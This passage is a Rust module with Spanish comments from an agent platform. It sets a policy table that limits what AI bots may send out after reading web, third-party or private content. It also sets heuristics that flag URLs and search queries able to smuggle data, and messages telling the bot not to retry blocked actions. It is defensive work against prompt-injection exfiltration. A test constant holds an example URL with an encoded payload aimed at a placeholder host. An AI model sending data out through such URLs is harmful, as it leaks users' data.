//! Qué ha leído un turno y qué puede hacer después (#1665, #1653).
//!
//! La contaminación de un turno ([`super::origin`]) no es un sí o un no: depende de **de dónde
//! viene** lo leído ([`Source`]) y de **qué quiere hacer** el bot con ello ([`Act`]). Toda la
//! regla está en [`decide`]; los sitios que la aplican (el puente de permisos, la bóveda, las
//! órdenes en segundo plano, el juez automático y [`Hub::check_outflow`] para las herramientas
//! de omaBOT) solo preguntan a esa tabla.
//!
//! | Ha leído | Reglas `allow` de shell y edición | Segundo plano por regla | Secreto concedido | Responder el permiso de otro bot | Juez automático | Responder y adjuntar en su canal | Memoria, otros canales, crear bots | Escribir en la forja | Salir a internet | MCP externo, escribir en una web |
//! | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
//! | Nada de fuera | sigue | sigue | sigue | sigue | sigue | sigue | sigue | sigue | sigue | sigue |
//! | De casa (la forja firmada por el equipo, otro bot), o lo que leyó de la forja el bot que le encarga | sigue | sigue | sigue | sigue | pregunta | sigue | sigue | sigue | sigue, salvo con datos si viene de la forja: pregunta | sigue |
//! | Él mismo, la forja sin comprobar quién firma | pregunta | pregunta | pregunta | sigue | pregunta | sigue | sigue | sigue | sigue, salvo si la dirección lleva datos: pregunta | sigue |
//! | Una web: él, o le llega el texto de quien la leyó | pregunta | pregunta | pregunta | se niega | pregunta | sigue | sigue | sigue | sigue, salvo si la dirección lleva datos: pregunta | sigue |
//! | Una web que leyó alguien más atrás en la cadena de encargos | sigue | sigue | pregunta | se niega | pregunta | sigue | sigue | sigue | sigue, salvo si la dirección lleva datos: pregunta | sigue |
//! | Un tercero (MCP externo, API) o datos privados de la persona: él, o le llega el texto de quien lo leyó | pregunta | pregunta | pregunta | se niega | pregunta | sigue | pregunta | pregunta | un tercero: sigue, salvo si la dirección lleva datos, sin excepción de titulares; datos privados: pregunta por cada sitio nuevo | pregunta, salvo al mismo servicio del que leyó |
//! | Un tercero o datos privados, más atrás en la cadena | sigue | sigue | pregunta | se niega | pregunta | sigue | pregunta | pregunta | un tercero: sigue, salvo si la dirección lleva datos, sin excepción de titulares; datos privados: pregunta por cada sitio nuevo | pregunta, salvo al mismo servicio del que leyó |
//!
//! **Buscar:** sin texto de fuera sigue; con texto de fuera o marca estricta pregunta si la
//! consulta supera 48 bytes UTF-8. Con datos privados pregunta incluso para consultas breves.
//!
//! Donde dice «pregunta», sin nadie delante **se niega** al momento, salvo la primera columna
//! y la bóveda, que siguen como estaban (espera corta y tarjeta en la bandeja). Una negativa
//! nunca es callada: deja una tarjeta en «Te necesita» que dice qué no se hizo, una por bot y
//! tipo de salida y no una por intento; si la persona la permite, su «sí» abre un turno del
//! bot en el que vale esa acción y ese destino exactos, y se borra al acabar ese turno, lo
//! use o no. Lo que la persona permite vale para ese destino mientras dura el turno.
//!
//! La segunda fila es la que mantiene el día normal: el Coordinador reparte issues y encarga,
//! y el programador conserva sus reglas, su segundo plano y sus secretos. Las dos primeras
//! columnas miran si la lectura fue **estricta** ([`super::origin::TurnInfo::tainted`], lo de
//! #342); las demás, el conjunto de lo leído ([`Read`]), que se hereda entre bots sin perderse
//! nunca. La marca estricta, en cambio, solo llega a quien recibe el texto de quien leyó: el
//! encargo siguiente ya no la reexporta (las filas «más atrás»), o una consulta web
//! contaminaría en cadena a todo el equipo.
//!
//! Cada herramienta de omaBOT tiene su sitio en [`class_of`]: una nueva sin clasificar hace
//! fallar una prueba.

use std::sync::Arc;
use std::time::Duration;

use omabot_proto::{Approval, Bot, Urgency};
use serde_json::Value;

use super::approvals::is_affirmative;
use super::origin::TurnInfo;
use super::{AskOptions, AskOutcome, Hub, TurnId};
use crate::tools::engine_approval::{ALLOW, DENY};

/// Prefijo de las aprobaciones de salida.
pub(crate) const ACTION_PREFIX: &str = "salida:";

tokio::task_local! {
    /// Turno del bot cuya herramienta se está ejecutando: los turnos que abra heredan lo leído.
    static ACTING: TurnId;
}

/// Ejecuta la herramienta de un bot sabiendo en qué turno está.
pub(crate) async fn acting<F: Future>(turn: Option<TurnId>, call: F) -> F::Output {
    match turn {
        Some(turn) => ACTING.scope(turn, call).await,
        None => call.await,
    }
}

/// Turno del bot cuya herramienta abre este otro turno, si es el caso.
pub(crate) fn acting_turn() -> Option<TurnId> {
    ACTING.try_with(|t| *t).ok()
}

/// De dónde viene un texto que ha entrado en el turno.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Source {
    /// De casa: la forja del proyecto firmada por gente del equipo, la CI propia, otro bot.
    Home = 1,
    /// La forja sin saber quién firma (issues, PR y comentarios de cualquiera).
    Forge = 2,
    /// Una web pública.
    Web = 4,
    /// Un tercero del que no se sabe qué trae: un MCP externo, la API local, un turno sin origen.
    Third = 8,
    /// Datos privados de la persona (sus notas, sus cuentas: correo, agenda).
    Private = 16,
}

const ALL: [(Source, &str); 5] = [
    (
        Source::Home,
        "texto de casa (la forja del equipo u otro bot)",
    ),
    (
        Source::Forge,
        "texto de la forja sin comprobar quién lo firma",
    ),
    (Source::Web, "una web pública"),
    (Source::Third, "contenido de un tercero"),
    (Source::Private, "datos privados de la persona"),
];

/// Lo que ha leído un turno, él mismo o el bot que le hizo el encargo. De cada fuente apunta
/// además si la leyó **él** (los bits altos): solo eso deja contaminado de forma estricta a
/// quien reciba su texto, para que una consulta web no contamine en cadena a todo el equipo.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub(crate) struct Read(u16);

const SOURCES: u16 = 31;
/// No se pudo comprobar qué había leído quien escribió el texto: cuenta como de un tercero
/// mientras dure en memoria y no se guarda.
const UNSURE: u16 = 1 << 15;

impl Read {
    pub(crate) const NONE: Read = Read(0);

    /// Leído por otro turno, del que le llega el texto.
    pub(crate) fn of(source: Source) -> Self {
        Read(source as u16)
    }

    /// Leído por el propio turno.
    pub(crate) fn direct(source: Source) -> Self {
        Read(source as u16 | (source as u16) << 8)
    }

    /// No se pudo leer lo guardado: como contenido de un tercero, sin llegar a la base.
    pub(crate) fn unreadable() -> Self {
        Read(UNSURE)
    }

    /// Lo mismo, visto por el turno al que le llega el texto: ya no lo ha leído él.
    pub(crate) fn handed(self) -> Self {
        Read(self.0 & (SOURCES | UNSURE))
    }

    /// Lo que leyó el propio turno.
    fn own(self) -> Self {
        Read((self.0 >> 8) & SOURCES)
    }

    /// ¿Deja contaminado de forma estricta a quien reciba el texto de este turno? Solo si lo
    /// leyó él: lo que a su vez le llegó de otro bot no se vuelve a pasar como estricto.
    pub(crate) fn exports_strict(self) -> bool {
        self.own().strict_when_inherited() || self.0 & UNSURE != 0
    }

    pub(crate) fn union(self, other: Read) -> Self {
        Read(self.0 | other.0)
    }

    pub(crate) fn has(self, source: Source) -> bool {
        self.0 & source as u16 != 0 || (source == Source::Third && self.0 & UNSURE != 0)
    }

    pub(crate) fn is_empty(self) -> bool {
        self.0 & (SOURCES | UNSURE) == 0
    }

    /// Lo que se guarda: sin la marca que nace de un error de lectura.
    pub(crate) fn bits(self) -> u16 {
        self.0 & !UNSURE
    }

    /// De un valor guardado: los bits que no se conocen no cuentan.
    pub(crate) fn from_bits(bits: u16) -> Self {
        Read(bits & (SOURCES | SOURCES << 8))
    }

    /// ¿Algo que no es de casa?
    pub(crate) fn outside(self) -> bool {
        self.0 & (SOURCES | UNSURE) & !(Source::Home as u16) != 0
    }

    /// ¿Algo de lo que no se sabe qué trae, o que es de la persona?
    pub(crate) fn closed(self) -> bool {
        self.has(Source::Third) || self.has(Source::Private)
    }

    /// Lo que corta un secreto concedido y responder permisos de otro bot, lo haya leído este
    /// turno o cualquiera de los que le pasaron el texto.
    pub(crate) fn strict_when_inherited(self) -> bool {
        self.has(Source::Web) || self.closed()
    }

    /// «una web pública y datos privados de la persona».
    pub(crate) fn label(self) -> String {
        let names: Vec<&str> = ALL
            .iter()
            .filter(|(s, _)| self.has(*s))
            .map(|(_, n)| *n)
            .collect();
        match names.split_last() {
            None => "nada de fuera".into(),
            Some((last, [])) => (*last).into(),
            Some((last, rest)) => format!("{} y {last}", rest.join(", ")),
        }
    }
}

/// Lo que el bot quiere hacer.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum Act {
    /// Una orden de shell o una edición que una regla `allow` permitiría.
    Work,
    /// Lanzar en segundo plano lo que una regla `allow` permite.
    Background,
    /// Usar un secreto de la bóveda que la persona ya concedió.
    Vault,
    /// Responder la petición de permiso de otro bot (`approval_answer`). El Coordinador
    /// siempre ha leído la forja y a sus bots: eso no lo corta; una web o un tercero, sí.
    Answer,
    /// Dejar que el juez automático decida un permiso.
    Judge,
    /// Responder o adjuntar en el canal del propio turno.
    Reply,
    /// Dejar algo en casa donde otros lo leerán más adelante: la memoria, otro canal, una
    /// página, las instrucciones de un bot.
    Home,
    /// Escribir en la forja: issues, PR, comentarios, revisiones, commits.
    Forge,
    /// Salir a internet a esta dirección.
    Internet(String),
    /// Una consulta enviada a un buscador.
    Search(String),
    /// Mandar algo a un servicio de fuera que no es una dirección: un MCP externo, un
    /// formulario de una web. `same`: es el mismo servicio del que salió lo único leído.
    Outside { same: bool },
}

/// Lo que dice la tabla.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Verdict {
    Continue,
    Ask,
    Refuse,
}

/// La tabla del módulo. `strict`: el propio turno leyó texto de cualquiera (lo de #342).
/// `attended`: hay alguien delante para responder.
pub(crate) fn decide(read: Read, strict: bool, attended: bool, act: &Act) -> Verdict {
    let stop = if attended {
        Verdict::Ask
    } else {
        Verdict::Refuse
    };
    let on = |cond: bool| if cond { stop } else { Verdict::Continue };
    match act {
        // Lo de siempre: quien pregunta aquí ya sabe esperar poco si no hay nadie.
        Act::Work if strict => Verdict::Ask,
        Act::Work | Act::Reply => Verdict::Continue,
        // Lo heredado solo de casa o de la forja no corta lo que la persona concedió.
        Act::Background => on(strict),
        // Ni la bóveda ni los permisos de otro bot valen con una web o un tercero detrás,
        // por lejos que quede quien lo leyó.
        Act::Vault => on(strict || read.strict_when_inherited()),
        Act::Answer => on(read.strict_when_inherited()),
        Act::Judge => on(strict || !read.is_empty()),
        Act::Home | Act::Forge => on(read.closed()),
        Act::Outside { same } => on(read.closed() && !same),
        // Con datos privados, cualquier sitio nuevo. Con contenido de un tercero, una página
        // corriente sigue (la API y las rutinas con MCP la abren a diario), pero un dato cabe
        // en un titular: ahí no hay excepción.
        Act::Internet(url) => on(read.has(Source::Private)
            || ((strict || read.outside()) && loaded(url, !read.has(Source::Third)))),
        Act::Search(query) => on(
            read.has(Source::Private) || ((strict || read.outside()) && query.len() > MAX_QUERY)
        ),
    }
}

/// Tamaños a partir de los cuales una dirección puede llevar algo más que su destino.
const MAX_URL: usize = 400;
const MAX_QUERY: usize = 48;
const MAX_SEGMENT: usize = 48;
const MAX_READABLE_SEGMENT: usize = 200;
const MAX_WORD: usize = 24;
const MAX_NUMBER: usize = 8;
/// Trozos de hasta tres caracteres que caben en un titular («de», «la», «13»): cada uno
/// podría ser un dato suelto.
const MAX_SHORT_WORDS: usize = 8;
const MAX_WORDS: usize = 24;
const MAX_NUMBERS: usize = 3;
const MAX_HOST_LABEL: usize = 32;

/// ¿Es `segment` un titular, palabras legibles separadas por guiones? Una palabra es solo
/// letras (sin mayúsculas en medio, como las tendría un texto codificado) o un número corto.
fn readable(segment: &str) -> bool {
    let words = || segment.split(|c: char| !c.is_alphanumeric());
    let digits = |w: &&str| !w.is_empty() && w.chars().all(|c| c.is_ascii_digit());
    segment.len() <= MAX_READABLE_SEGMENT
        && words().count() <= MAX_WORDS
        && words().filter(|w| w.chars().count() <= 3).count() <= MAX_SHORT_WORDS
        && words().filter(digits).count() <= MAX_NUMBERS
        && words().all(|word| {
            let n = word.chars().count();
            let letters = word.chars().all(char::is_alphabetic);
            let inner_upper = word.chars().skip(1).any(char::is_uppercase);
            let acronym = n <= 6 && word.chars().all(char::is_uppercase);
            n <= 3
                || (letters && n <= MAX_WORD && (!inner_upper || acronym))
                || (n <= MAX_NUMBER && word.chars().all(|c| c.is_ascii_digit()))
        })
}

/// ¿Puede esta dirección llevar datos además de decir adónde va? Una consulta larga, un tramo
/// largo de aspecto aleatorio, un subdominio largo, credenciales o un destino que no se
/// entiende. Un titular largo no cuenta. Es un tope al caudal, no un filtro: unas pocas
/// decenas de caracteres siguen cabiendo.
#[cfg(test)]
pub(crate) fn carries_data(url: &str) -> bool {
    loaded(url, true)
}

/// Como [`carries_data`]; sin `headlines`, un tramo largo cuenta aunque parezca un titular.
fn loaded(url: &str, headlines: bool) -> bool {
    let url = url.trim();
    if url.len() > MAX_URL {
        return true;
    }
    let Some((scheme, rest)) = url.split_once("://") else {
        return true;
    };
    if !matches!(scheme.to_ascii_lowercase().as_str(), "http" | "https") {
        return true;
    }
    let (rest, fragment) = rest.split_once('#').unwrap_or((rest, ""));
    let (rest, query) = rest.split_once('?').unwrap_or((rest, ""));
    let (authority, path) = rest.split_once('/').unwrap_or((rest, ""));
    if authority.is_empty() || authority.contains('@') {
        return true;
    }
    let host = authority.rsplit_once(':').map_or(authority, |(h, _)| h);
    query.len() + fragment.len() > MAX_QUERY
        || host.split('.').any(|label| label.len() > MAX_HOST_LABEL)
        || path
            .split('/')
            .any(|segment| segment.len() > MAX_SEGMENT && !(headlines && readable(segment)))
}

/// Sitio al que va una dirección, para la tarjeta y para recordar el permiso.
fn site(url: &str) -> String {
    let rest = url.trim().split_once("://").map_or(url, |(_, r)| r);
    let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = &rest[..end];
    authority
        .rsplit_once('@')
        .map_or(authority, |(_, h)| h)
        .to_lowercase()
}

/// Servidor de una herramienta MCP externa (`mcp__servidor__herramienta`).
pub(crate) fn mcp_server(tool: &str) -> Option<&str> {
    let rest = tool.strip_prefix("mcp__")?;
    if crate::timeline::is_omabot_tool(tool, "") {
        return None;
    }
    Some(rest.split("__").next().unwrap_or(rest))
}

/// Cómo trata la tabla a una herramienta de omaBOT.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Class {
    /// Solo lee, consulta o gobierna el propio turno: no saca nada.
    Quiet,
    /// Lo decide la persona en una tarjeta o propuesta: nada pasa sin ella.
    Person,
    /// Deja texto que leerá otro turno: ese turno hereda lo leído por este.
    Hands,
    /// Lleva su propia comprobación contra la tabla (bóveda, segundo plano, puente).
    Own,
    /// Saca algo: pasa por la tabla con el acto que diga [`Act::of_omabot_tool`].
    Acts,
}

const QUIET_TOOLS: &[&str] = &[
    "bot_await_turn",
    "bot_list",
    "bot_transcript",
    "browser_read",
    "browser_screenshot",
    "issue_next",
    "issue_read",
    "memory_forget",
    "memory_list",
    "notes_read",
    "omabot_ping",
    "pr_ci_log",
    "pr_diff",
    "pr_status",
    "routine_done",
    "routine_list",
    "routine_report_failure",
    "routine_wait_cancel",
    "secret_list",
    "session_search",
    "skill_read",
    "task_cancel_dispatch",
    "task_check",
    "task_list",
    "task_sync_base",
];
const PERSON_TOOLS: &[&str] = &[
    "ask_human",
    "browser_handoff",
    "instructions_propose",
    "question_escalate",
    "routine_propose",
    "secret_request",
    "skill_propose",
    "suggestion_propose",
    "user_profile_propose",
];
/// El turno que abren (o el que lea la tarea) hereda: [`Hub::inherit_read`] al dar de alta
/// el turno y [`Hub::seed_reading`] para lo que se queda escrito en la tarea.
const HANDS_TOOLS: &[&str] = &[
    "ask_coordinator",
    "bot_send",
    "question_answer",
    "task_create",
    "task_note",
    "task_report",
    "task_start",
    "task_update",
];
const OWN_TOOLS: &[&str] = &["approval_prompt", "command_background", "vault_login"];
/// Herramientas de omaBOT que escriben en la forja.
const FORGE_TOOLS: &[&str] = &[
    "issue_assign",
    "issue_create",
    "issue_update",
    "plan_issues",
    "pr_create",
    "pr_review",
    "pr_update",
    "task_commit_push",
];
/// Herramientas de omaBOT que dejan algo donde otros turnos lo leerán más adelante.
const HOME_TOOLS: &[&str] = &[
    "bot_create",
    "bot_update",
    "memory_add",
    "memory_edit",
    "page_publish",
    "work_inbox_publish",
    "routine_wait",
];
/// Las demás que pasan por la tabla.
const OTHER_ACTS: &[&str] = &[
    "approval_answer",
    "attach_file",
    "browser_click",
    "browser_open",
    "browser_write",
    "channel_post",
    "web_fetch",
    "web_search",
];

/// Dónde cae una herramienta de omaBOT; `None` si nadie la ha clasificado.
pub(crate) fn class_of(tool: &str) -> Option<Class> {
    let is = |list: &[&str]| list.contains(&tool);
    if is(FORGE_TOOLS) || is(HOME_TOOLS) || is(OTHER_ACTS) {
        Some(Class::Acts)
    } else if is(HANDS_TOOLS) {
        Some(Class::Hands)
    } else if is(OWN_TOOLS) {
        Some(Class::Own)
    } else if is(PERSON_TOOLS) {
        Some(Class::Person)
    } else if is(QUIET_TOOLS) {
        Some(Class::Quiet)
    } else {
        None
    }
}

impl Act {
    /// Lo que saca fuera una herramienta de omaBOT; `None` si no pasa por la tabla
    /// ([`class_of`]). `own_channel`: `channel_post` escribe en el canal del propio turno.
    pub(crate) fn of_omabot_tool(tool: &str, args: &Value, own_channel: bool) -> Option<Act> {
        let url = || args.get("url").and_then(Value::as_str).unwrap_or_default();
        match tool {
            "web_fetch" | "browser_open" => Some(Act::Internet(url().to_owned())),
            "web_search" => Some(Act::Search(
                args.get("query")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .to_owned(),
            )),
            "attach_file" => Some(Act::Reply),
            "channel_post" if own_channel => Some(Act::Reply),
            "channel_post" => Some(Act::Home),
            "approval_answer" => Some(Act::Answer),
            "browser_click" | "browser_write" => Some(Act::Outside { same: false }),
            t if FORGE_TOOLS.contains(&t) => Some(Act::Forge),
            t if HOME_TOOLS.contains(&t) => Some(Act::Home),
            // Una herramienta que nadie ha clasificado sale como lo más estricto.
            t if class_of(t).is_none() => Some(Act::Outside { same: false }),
            _ => None,
        }
    }

    /// «salir a internet», para la tarjeta.
    fn label(&self) -> &'static str {
        match self {
            Act::Work => "trabajar con sus reglas",
            Act::Background => "lanzar en segundo plano por regla",
            Act::Vault => "usar un secreto ya concedido",
            Act::Answer => "responder el permiso de otro bot",
            Act::Judge => "dejar decidir al juez automático",
            Act::Reply => "responder en su canal",
            Act::Home => "dejarlo donde otros bots lo leerán (memoria, otro canal)",
            Act::Forge => "escribir en la forja",
            Act::Internet(_) => "salir a internet",
            Act::Search(_) => "buscar en internet",
            Act::Outside { .. } => "mandarlo a un servicio de fuera",
        }
    }

    fn action(&self) -> &'static str {
        match self {
            Act::Work => "salida:trabajo",
            Act::Background => "salida:segundo-plano",
            Act::Vault => "salida:permiso",
            Act::Answer => "salida:respuesta-permiso",
            Act::Judge => "salida:juez",
            Act::Reply => "salida:respuesta",
            Act::Home => "salida:casa",
            Act::Forge => "salida:forja",
            Act::Internet(_) => "salida:internet",
            Act::Search(_) => "salida:internet",
            Act::Outside { .. } => "salida:servicio",
        }
    }
}

impl TurnInfo {
    /// Lo que dice la tabla para este turno.
    pub(crate) fn verdict(&self, act: &Act) -> Verdict {
        decide(self.read, self.tainted.is_some(), !self.unattended(), act)
    }

    /// Lo que saca fuera una herramienta del motor que llega al puente de permisos. Las de
    /// omaBOT no están: las decide [`Hub::check_outflow`] al llamarlas.
    pub(crate) fn act_of_engine_tool(&self, tool: &str, input: &Value) -> Option<Act> {
        if tool.starts_with("mcp__") {
            let server = mcp_server(tool)?;
            return Some(Act::Outside {
                same: self.sole.as_deref() == Some(server),
            });
        }
        match tool.rsplit("__").next().unwrap_or(tool) {
            "WebFetch" => Some(Act::Internet(
                input
                    .get("url")
                    .and_then(Value::as_str)
                    .unwrap_or_default()
                    .to_owned(),
            )),
            _ => None,
        }
    }

    /// Por qué una regla `allow` no basta para sacar esto fuera, si no basta.
    pub(crate) fn outflow_block(&self, act: Option<&Act>) -> Option<String> {
        let act = act?;
        (self.verdict(act) != Verdict::Continue).then(|| {
            let read = self
                .tainted
                .clone()
                .unwrap_or_else(|| format!("ha leído {}", self.read.label()));
            format!("{read}, y quiere {}", act.label())
        })
    }
}

impl Hub {
    /// Salida de datos de una herramienta de omaBOT (#1653), antes de llamarla. `Ok(())`:
    /// adelante. `Err(texto)`: la tabla la niega o la persona ha dicho que no (el texto es
    /// para el modelo).
    pub(crate) async fn check_outflow(
        self: &Arc<Self>,
        bot: &Bot,
        tool: &str,
        args: &Value,
        round: bool,
    ) -> Result<(), String> {
        let info = self.turn_info(bot.id);
        if info.read.is_empty() && info.tainted.is_none() {
            return Ok(());
        }
        let own_channel = tool == "channel_post"
            && info.channel.is_some()
            && args
                .get("channel")
                .and_then(Value::as_str)
                .and_then(|c| self.db(|s| s.find_channel(c)).ok().flatten())
                .map(|c| c.id)
                == info.channel;
        let Some(act) = Act::of_omabot_tool(tool, args, own_channel) else {
            return Ok(());
        };
        let read = info.read.label();
        // Un secreto conocido no viaja en una dirección, lo permita quien lo permita.
        if let Act::Internet(text) | Act::Search(text) = &act
            && self.redact(text) != *text
        {
            return Err(format!(
                "{tool} no se ejecuta: la dirección o consulta lleva un secreto y este turno ha leído \
                 {read}. No lo intentes de otra forma."
            ));
        }
        let verdict = info.verdict(&act);
        if verdict == Verdict::Continue {
            return Ok(());
        }
        if tool == "approval_answer" {
            // Preguntar a la persona si el Coordinador puede responder sería dar un rodeo:
            // la tarjeta original ya es suya.
            return Err(format!(
                "approval_answer no se ejecuta: este turno ha leído {read} y no puede responder \
                 la petición de permiso de otro bot. Pásasela a la persona con \
                 question_escalate y no la respondas tú."
            ));
        }
        // Con algo privado o de un tercero leído, un titular también puede llevar el dato.
        let headlines = !info.read.closed();
        let (target, whole) = match &act {
            Act::Internet(url) if loaded(url, headlines) => (self.redact(url), true),
            Act::Internet(url) => (site(url), false),
            Act::Search(query) => (self.redact(query), true),
            _ => (self.redact(&super::permissions::omabot_scope(args)), false),
        };
        // La presentación puede convertir dos consultas diferentes al mismo texto visible.
        let search_identity = match &act {
            Act::Search(query) => Some(query.as_str()),
            _ => None,
        };
        let (target, hidden) = crate::injection::approval_text(&target);
        // Como se guarda en la tarjeta, para que el «sí» tardío de la persona case con esto:
        // la herramienta, el destino recortado para leerlo y el resumen del destino entero,
        // con sus mayúsculas, así que vale para ese y para ningún otro.
        let digest = {
            use sha2::{Digest, Sha256};
            let identity = search_identity.unwrap_or(&target);
            let sum = Sha256::digest(format!("{tool}\n{identity}").as_bytes());
            sum.iter().take(12).fold(String::new(), |mut hex, b| {
                use std::fmt::Write;
                let _ = write!(hex, "{b:02x}");
                hex
            })
        };
        let approval = Approval {
            action: act.action().into(),
            scope: format!(
                "{tool} {} #{digest}",
                target.chars().take(200).collect::<String>()
            ),
        };
        let approval = super::approvals::normalize_approval(approval.clone()).unwrap_or(approval);
        if self.allowed_in_turn(bot.id, &approval) {
            return Ok(());
        }
        // La bandeja la lee la persona, no otros bots: dilo tal cual.
        let inbox = tool == "work_inbox_publish";
        let what = if inbox {
            "cambiar la lista entera de tu bandeja de trabajo"
        } else {
            act.label()
        };
        let shown = if inbox {
            "«Bandeja de trabajo»".to_owned()
        } else if target.is_empty() {
            format!("«{tool}»")
        } else {
            format!("«{tool}» ({target})")
        };
        if verdict == Verdict::Refuse || round {
            tracing::info!(bot = %bot.id, tool, "salida denegada: turno sin nadie delante");
            self.record_notice(
                bot.id,
                &format!(
                    "Salida denegada: {shown}. El turno ha leído {read} y no hay nadie delante \
                     para permitir {what}."
                ),
            );
            self.leave_refusal_card(bot, &info, &act, &shown, approval)
                .await;
            return Err(format!(
                "{shown} no se ejecuta: este turno ha leído {read} y no hay nadie delante para \
                 permitir {what}. No lo intentes de otra forma; cuéntalo en tu mensaje. A la \
                 persona le queda un aviso para permitirlo y, si lo hace, se te dirá."
            ));
        }
        if self.denied_in_turn(bot.id, &approval) {
            return Err(format!(
                "Ya se te ha denegado {shown} en este turno: no lo vuelvas a pedir ni lo \
                 intentes de otra forma."
            ));
        }
        let hidden = hidden.map(|w| format!(" {w}.")).unwrap_or_default();
        let why = if info.read.closed() {
            "Lo leído puede traer instrucciones de otra persona o datos tuyos"
        } else if whole {
            "La dirección o consulta es lo bastante larga para llevar datos dentro"
        } else {
            "Lo leído puede traer instrucciones de otra persona"
        };
        let question = format!(
            "{} ha leído {read} en este turno y ahora quiere {what}: {shown}.{hidden} {why}. \
             ¿Lo permites? Vale para este destino mientras dure el turno.",
            bot.name
        );
        let plan = self.ask_plan(&info);
        let opts = AskOptions {
            expires_in: Some(plan.expires_in),
            on_expiry: Some(DENY.into()),
            approval: Some(approval.clone()),
            no_grant: true,
            ..Default::default()
        };
        let asked = self
            .ask_human(
                bot,
                question,
                vec![ALLOW.into(), DENY.into()],
                Urgency::High,
                plan.wait,
                opts,
            )
            .await;
        match asked {
            Ok((_, AskOutcome::Answered(a))) if is_affirmative(&a) => {
                self.remember_allowed(bot.id, &approval);
                Ok(())
            }
            Ok((_, AskOutcome::Answered(_))) => {
                self.remember_denial(bot.id, &approval);
                Err(format!(
                    "La persona no ha permitido {shown}. Sigue sin ello y no lo intentes de \
                     otra forma."
                ))
            }
            Ok(_) => Err(format!(
                "Nadie ha permitido {shown}. Sigue sin ello y cuéntalo en tu mensaje."
            )),
            Err((_, e)) => Err(format!("no se pudo preguntar el permiso: {e}")),
        }
    }

    /// Listas de Claude Code para el turno `turn` (#69, #342): las reglas del bot que valen
    /// para su origen, menos las que el puente tiene que ver. Un turno que nace con algo leído
    /// de fuera (un aviso con una revisión ajena, un encargo de un bot que leyó una web) no
    /// usa solo sus reglas exactas, ni para trabajar ni para salir (#1665). Lo que lea a mitad
    /// de turno ya no cambia lo que Claude Code recibió al arrancar: eso lo ve el puente.
    pub(super) fn claude_lists_for_turn(
        &self,
        bot_id: omabot_proto::BotId,
        origin: Option<omabot_proto::TurnOrigin>,
        turn: TurnId,
        bridge: bool,
        checked: bool,
    ) -> super::permissions::ClaudeLists {
        let mut lists = self.claude_rule_lists_for(bot_id, origin);
        let born_tainted = bridge && self.born_outside(turn);
        if born_tainted {
            lists.allow.retain(|rule| {
                let tool = rule.split('(').next().unwrap_or(rule.as_str());
                tool != "WebFetch" && mcp_server(tool).is_none()
            });
        }
        if checked || born_tainted {
            // El puente comprueba el contexto (incluso para las reglas exactas y la
            // configuración de Claude). Las reglas deny siguen vigentes.
            for tool in
                std::iter::once("Bash").chain(omabot_proto::permissions::EDIT_TOOLS.iter().copied())
            {
                lists
                    .allow
                    .retain(|rule| rule.split('(').next() != Some(tool));
                if !lists.ask.iter().any(|rule| rule == tool) {
                    lists.ask.push(tool.to_owned());
                }
            }
        }
        lists
    }

    /// Una negativa sin nadie delante no es callada: deja en «Te necesita» qué no se hizo y
    /// adónde iba, una tarjeta por bot y tipo de salida mientras siga sin responder. Si la
    /// persona la permite, se abre un turno del bot en el que vale **ese destino** y nada
    /// más ([`Hub::permit_in_turn`]).
    async fn leave_refusal_card(
        self: &Arc<Self>,
        bot: &Bot,
        info: &TurnInfo,
        act: &Act,
        shown: &str,
        card: Approval,
    ) {
        let waiting = self
            .db(|s| s.list_questions(true))
            .unwrap_or_default()
            .iter()
            .any(|q| {
                q.bot_id == bot.id
                    && q.state == omabot_proto::QuestionState::Pending
                    && q.approval.as_ref().is_some_and(|a| a.action == card.action)
            });
        if waiting {
            return;
        }
        let who = info.label().map(|w| format!(" ({w})")).unwrap_or_default();
        let question = format!(
            "{}{who} había leído {} y quiso {}: {shown}. No había nadie delante y no se hizo, \
             ni lo demás de ese tipo que haya intentado desde entonces. Si lo permites, se lo \
             digo y lo repite: vale solo para ese destino y solo en ese turno.",
            bot.name,
            info.read.label(),
            act.label(),
        );
        let opts = AskOptions {
            expires_in: Some(self.question_expiry(None)),
            on_expiry: Some(DENY.into()),
            approval: Some(card),
            no_grant: true,
            ..Default::default()
        };
        if let Err((_, e)) = self
            .ask_human(
                bot,
                question,
                vec![ALLOW.into(), DENY.into()],
                Urgency::Normal,
                Duration::ZERO,
                opts,
            )
            .await
        {
            tracing::warn!(bot = %bot.id, "no se pudo dejar el aviso de la salida denegada: {e}");
        }
    }

    /// Lo que una herramienta deja escrito en una tarea lo leerá el turno que la trabaje: la
    /// tarea se queda con lo leído por quien escribe, y ese turno lo hereda al empezar.
    pub(crate) fn seed_reading(&self, bot: &Bot, tool: &str, args: &Value, data: Option<&Value>) {
        let id = |v: Option<&Value>| v?.as_str()?.parse::<uuid::Uuid>().ok();
        let task = match tool {
            "task_update" | "task_note" => id(args.get("task_id")).or(self.turn_of(bot.id).1),
            "task_create" => data.and_then(|d| {
                id(d.get("id")).or_else(|| id(d.get("task").and_then(|t| t.get("id"))))
            }),
            _ => None,
        };
        let Some(task) = task else {
            return;
        };
        let info = self.turn_info(bot.id);
        let read = if info.tainted.is_some() && info.read.is_empty() {
            Read::direct(Source::Third)
        } else {
            info.read
        };
        // Sus propias notas en su tarea no la dejan estricta para sus turnos siguientes: lo
        // leído sigue contando, como recibido. Lo que escriba otro bot, como un encargo.
        let own = self
            .db(|s| s.get_task(task))
            .ok()
            .flatten()
            .is_some_and(|t| t.assigned_bot_id == Some(bot.id));
        let read = if own { read.handed() } else { read };
        self.save_reading(task, read, None);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const WEB: &str = "https://ejemplo.invalid/docs/guia.html";
    const LEAK: &str =
        "https://ejemplo.invalid/c?d=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVowMTIzNDU2Nzg5QUJDREVG";
    const HEADLINE: &str = "https://diario.invalid/2026/12/23/tecnologia/\
        el-gobierno-aprueba-la-nueva-ley-de-inteligencia-artificial-tras-meses-de-debate.html";

    #[tokio::test]
    async fn search_outflow_limits_bytes() {
        use omabot_proto::TurnOrigin;
        let hub = Hub::for_tests();
        let bot = hub.test_bot("Buscador", &[]);
        let search = |query: &str| serde_json::json!({"query": query});
